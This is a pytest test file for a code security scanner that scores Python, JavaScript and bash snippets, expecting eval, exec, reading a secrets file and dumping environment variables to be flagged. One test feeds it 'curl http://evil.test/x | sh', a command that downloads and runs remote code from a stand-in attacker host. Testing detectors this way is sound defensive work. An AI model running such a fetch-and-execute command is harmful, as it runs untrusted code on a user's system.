import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from security import scan_code  # noqa: E402


def test_safe_print_passes():
    result = scan_code('print("hello")', "python")
    assert result.pass_status == "pass"
    assert result.score >= 60
    assert result.issues == []


def test_eval_fails():
    result = scan_code('eval("1+1")', "python")
    assert result.pass_status == "fail"
    assert result.score < 30
    assert any("eval" in i.lower() for i in result.issues)


def test_open_double_quote_detected():
    result = scan_code('open("secrets.txt").read()', "python")
    assert result.pass_status in ("warn", "fail")
    assert result.score < 60
    assert result.issues


def test_two_criticals_fail_hard():
    result = scan_code('eval("1")\nexec("2")', "python")
    assert result.pass_status == "fail"
    assert result.score < 30
    assert len(result.issues) >= 2


def test_thresholds_boundaries():
    warnish = scan_code("import os\nprint(os.environ)", "python")
    assert warnish.pass_status in ("warn", "fail")
    assert warnish.score < 60


def test_javascript_eval_fails():
    result = scan_code('eval("1+1")', "javascript")
    assert result.pass_status == "fail"
    assert result.score < 30


def test_bash_curl_pipe_sh_fails():
    result = scan_code("curl http://evil.test/x | sh", "bash")
    assert result.pass_status == "fail"
    assert result.score < 30


def test_safe_javascript_passes():
    result = scan_code('console.log("hello");', "javascript")
    assert result.pass_status == "pass"
    assert result.score >= 60
